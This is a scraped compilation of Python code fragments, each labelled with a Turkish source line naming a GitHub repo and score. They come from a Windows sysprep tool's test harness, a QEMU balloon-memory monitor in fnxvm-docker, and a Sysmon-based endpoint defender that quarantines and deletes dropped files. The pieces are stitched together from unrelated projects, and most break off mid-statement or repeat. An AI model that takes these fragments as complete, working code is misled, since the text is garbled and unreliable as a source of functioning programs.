    return completed.returncode, (completed.stdout + completed.stderr).decode("utf-8", "replace")


def make_plan(directory: str) -> None:
    """造一份最小运行计划：两个阶段、3 个必然成功的任务。"""
    os.makedirs(directory, exist_ok=True)
    task = {
        "type": "run",
        "commandLine": "cmd.exe /c exit 0",
        "windowStyle": "hidden",
        "waitStrategy": "wait",
    }
    plan = {
        "schemaVersion": 1,
        "driveTable": {"source": "file", "drives": []},
        "presenta

# --------------------------------------------------------------------
# KAYNAK: github.com/misakano7545/opensyspreptool (puan 449.5)
def check(name: str, ok: bool, detail: str = "") -> bool:
    global _checks
    _checks += 1
    if ok:
        _say(f"  PASS  {name}")
    else:
        _say(f"  FAIL  {name}" + (f"  [{detail}]" if detail else ""))
        _failures.append(name)
    return ok


def run(args: list[str]) -> tuple[int, str]:
    completed = subprocess.run(args, capture_output=True, timeout=300, check=False)
    return completed.returncode, (completed.stdout + completed.stderr).decode("utf-8", "replace")


# ---------------------------------------------------------------- 夹具构造


def craft_kernel(path: str, major: int, minor: int) -> None:
    """只带 PE 头的最小 ntoskrnl.exe —— 够读 MajorOperatingSystemVersion。"""
    data = bytearray(0x200)
    data[0:2] = b"MZ"
    struct.pack_into("<I", data, 0x3C, 0x80)          # e_lfanew
    data[0x80:0x84] = b"PE\0\0"
    struct.pack_into("<H", data, 0x84, 0x8664)        #

# --------------------------------------------------------------------
# KAYNAK: github.com/misakano7545/opensyspreptool (puan 449.5)
def check(name: str, ok: bool, detail: str = "") -> bool:
    global _checks
    _checks += 1
    mark = "PASS" if ok else "FAIL"
    line = f"  {mark}  {name}"
    if detail:
        line += f"  ({detail})"
    _say(line)
    if not ok:
        _failures.append(name)
        _say(f"::error::FAIL  {name}")
    return ok


def skip(name: str, reason: str) -> None:
    _skips.append(name)
    _say(f"  SKIP  {name}  —— {reason}")


def is_elevated() -> bool:
    """当前进程是否已提权（实现放在 peinfo，多个闸门共用）。"""
    return peinfo.is_elevated()


def verify_products(paths: list[str]) -> None:
    section("清单与子系统")
    for path in paths:
        name = os.path.basename(path)
        if not os.path.isfile(path):
            check(f"{name} 存在", False, path)
            continue

        level = peinfo.execution_level(path)
        check(
            f"{name} 的清单声明 {EXPECTED_LEVEL[name]}",
            level =

# --------------------------------------------------------------------
# KAYNAK: github.com/dgcosenza/fnxvm-docker (puan 436.5)
def resolve_guest(os_name: str, arch: str = "amd64", extra: list[str] | None = None) -> dict:
    cmd = [sys.executable, "src/fnxvm-resolve", os_name, "--arch", arch, "--json"]
    if extra:
        cmd.extend(extra)
    proc = subprocess.run(cmd, capture_output=True, text=True, timeout=60, check=False)
    if proc.returncode != 0:
        return {"os": os_name, "arch": arch, "error": proc.stderr.strip()}
    return json.loads(proc.stdout)


def main() -> int:
    dockerfile = Path("Dockerfile").read_text(encoding="utf-8")
    token = os.environ.get("GH_TOKEN", "").strip()
    if not token:
        raise SystemExit("ERROR: GH_TOKEN is required for authenticated release resolution")

    pin_win = pinned_arg(dockerfile, "WINDOWS_VERSION") or "6.06"
    pin_qemu = pinned_arg(dockerfile, "QEMU_VERSION") or "7.50"
    pin_rel = pinned_arg(dockerfile, "FNXVM_RELEASE")

    win_rel = fetch_jso

# --------------------------------------------------------------------
# KAYNAK: github.com/dgcosenza/fnxvm-docker (puan 436.5)
async def _get_host_qemu_guest_mem_rss(qmp: QMPClient, qemu_pid: int) -> Optional[int]:
    """Returns bytes of guest RAM currently in rss, by parsing /proc/<pid>/smaps looking for
    mappings matching qemu memory backend device blocks by sizes."""
    guest_mem_rss = 0
    try:
        qemu_mem_devices = await qmp_get_memory_dev(qmp)

        if qemu_mem_devices is None:
            log.debug("No memory devices found")
            return None

        unmatched_targets = [
            size_bytes
            for node in qemu_mem_devices
            if (size_bytes := node.get("size", 0)) > 0
        ]

        if not unmatched_targets:
            log.debug("No valid memory targets found from memory devices")
            return None

        def check_block(block_size: int) -> int:
            # Check if this block matches one of our expected remaining QMP memory backends.
            #

# --------------------------------------------------------------------
# KAYNAK: github.com/dgcosenza/fnxvm-docker (puan 436.5)
def check_block(block_size: int) -> int:
            # Check if this block matches one of our expected remaining QMP memory backends.
            # Use a 2MB tolerance to account for page alignment/hugepages.
            matched_target = next(
                (
                    target 
                    for target in unmatched_targets 
                    if abs(block_size - target) <= SMAPS_BLOCK_SIZE_TOLERANCE
                ), 
                None
            )
            
            if matched_target is not None:
                unmatched_targets.remove(matched_target)
                return True
            
            return False

        current_block: Dict[str, int] = {}
        
        with open(f"/proc/{qemu_pid}/smaps", "r") as f:
            for line in f:
                if SMAPS_BLOCK_HEADER_PATTERN.match(line):
                    # New block, handle pr

# --------------------------------------------------------------------
# KAYNAK: github.com/dgcosenza/fnxvm-docker (puan 436.5)
def _is_process_alive(pid: int) -> bool:
    """Check if a process with the given PID is still running."""
    try:
        os.kill(pid, 0)
        return True
    except ProcessLookupError:
        return False
    except PermissionError:
        return True
    except OSError:
        return False


async def qmp_wait_connected(sock_path: str, interval: int = 5, qemu_pid: int = -1) -> QMPClient:
    """Create and connect a QMPClient, retrying until successful or QEMU exits."""
    while True:
        if qemu_pid > 0 and not _is_process_alive(qemu_pid):
            raise ConnectionError("QEMU process (pid %d) is no longer running" % qemu_pid)
        qmp = QMPClient("balloon-monitor")
        try:
            await qmp.connect(sock_path)
            log.debug("QMP connection established.")
            return qmp
        except Exception as e:
            log.debug("QMP connect failed: %

# --------------------------------------------------------------------
# KAYNAK: github.com/dgcosenza/fnxvm-docker (puan 436.5)
async def qmp_get_guest_ram_stats(qmp: QMPClient) -> Optional[Tuple[int, int, Optional[int]]]:
    """Returns (available_ram - excluding cache -, total_ram, last_update_timestamp), or None if stats are not available.
    last_update_timestamp is the Unix timestamp (seconds) when the guest last updated its stats."""
    resp = cast(Dict[str, Any], await qmp.execute("qom-get", {"path": "/machine/peripheral/balloon0", "property": "guest-stats"}))
    log.debug("get_guest_stats: %s", resp)
    last_update: Optional[int] = resp.get("last-update")
    stats = resp.get("stats", {})
    tot_mem = _qmp_int(stats.get("stat-total-memory", -1))
    if tot_mem >= 0:
        avail_mem = _qmp_int(stats.get("stat-available-memory", -1))
        if avail_mem >= 0:
            return avail_mem, tot_mem, last_update
        free_mem = _qmp_int(stats.get("stat-free-memory", -1))
        cache_mem = _qmp_int

# --------------------------------------------------------------------
# KAYNAK: github.com/dgcosenza/fnxvm-docker (puan 436.5)
async def _compute_guest_ram_usage(self, qmp: QMPClient) -> Optional[int]:
        """Returns the estimated guest RAM usage in bytes, excluding caches."""
        
        guest_ram_usage = None

        # Try to calculate actual guest memory usage from guest stats (to exclude cache)
        guest_stats = await qmp_get_guest_ram_stats(qmp)
        if guest_stats is not None:
            guest_stats_mem_avail, guest_stats_mem_total, guest_stats_time = guest_stats
            guest_stats_mem_used = guest_stats_mem_total - guest_stats_mem_avail

            # Check working mode of balloon driver:
            #  * When the guest reports a system memory matching the initial (not ballooned) memory, the balloon
            #    driver (in older Linux Kernels and current Windows) is working by reserving memory into the guest,
            #    with balloon size that is reported as used guest

# --------------------------------------------------------------------
# KAYNAK: github.com/manaf-dev1/sentinel-firewall (puan 433.5)
def start_windows_sysmon():
    """Drain Sysmon Operational events (process create / connect / file create)."""
    global _sensor_mode
    try:
        import win32evtlog  # noqa: F401  (pywin32)
    except Exception:
        return False

    def loop():
        import win32evtlog
        srv, chan, flags = None, "Microsoft-Windows-Sysmon/Operational", \
            win32evtlog.EvtQueryChannelPath | win32evtlog.EvtQueryReverseDirection
        while True:
            try:
                h = win32evtlog.EvtQuery(chan, flags)
                evts = win32evtlog.EvtNext(h, 40)
                for ev in evts:
                    xml = win32evtlog.EvtRender(ev, win32evtlog.EvtRenderEventXml)
                    _parse_sysmon_xml(xml)
            except Exception:
                pass
            time.sleep(2)

    _sensor_mode = "Sysmon"
    threading.Thread(target=loop, daemon=True).start(

# --------------------------------------------------------------------
# KAYNAK: github.com/manaf-dev1/sentinel-firewall (puan 433.5)
def _quarantine_then_delete(path):
    """Copy to quarantine (forensics) then delete the original. Returns True/False."""
    try:
        if not path or not os.path.exists(path):
            return False
        os.makedirs(QUARANTINE, exist_ok=True)
        tag = hashlib.sha1(path.encode("utf-8", "replace")).hexdigest()[:12]
        dest = os.path.join(QUARANTINE, f"{tag}_{os.path.basename(path)}")
        try:
            import shutil
            shutil.copy2(path, dest)
        except Exception:
            pass
        os.remove(path)
        return True
    except Exception:
        return False


def do_remediate(pid, process_name=""):
    """Kill the process AND delete everything it created (tracked dropped files +
    its image if it ran from a volatile dir). 'Delete everything this app has done'."""
    removed, exe = [], ""
    try:
        p = psutil.Process(pid)
        exe

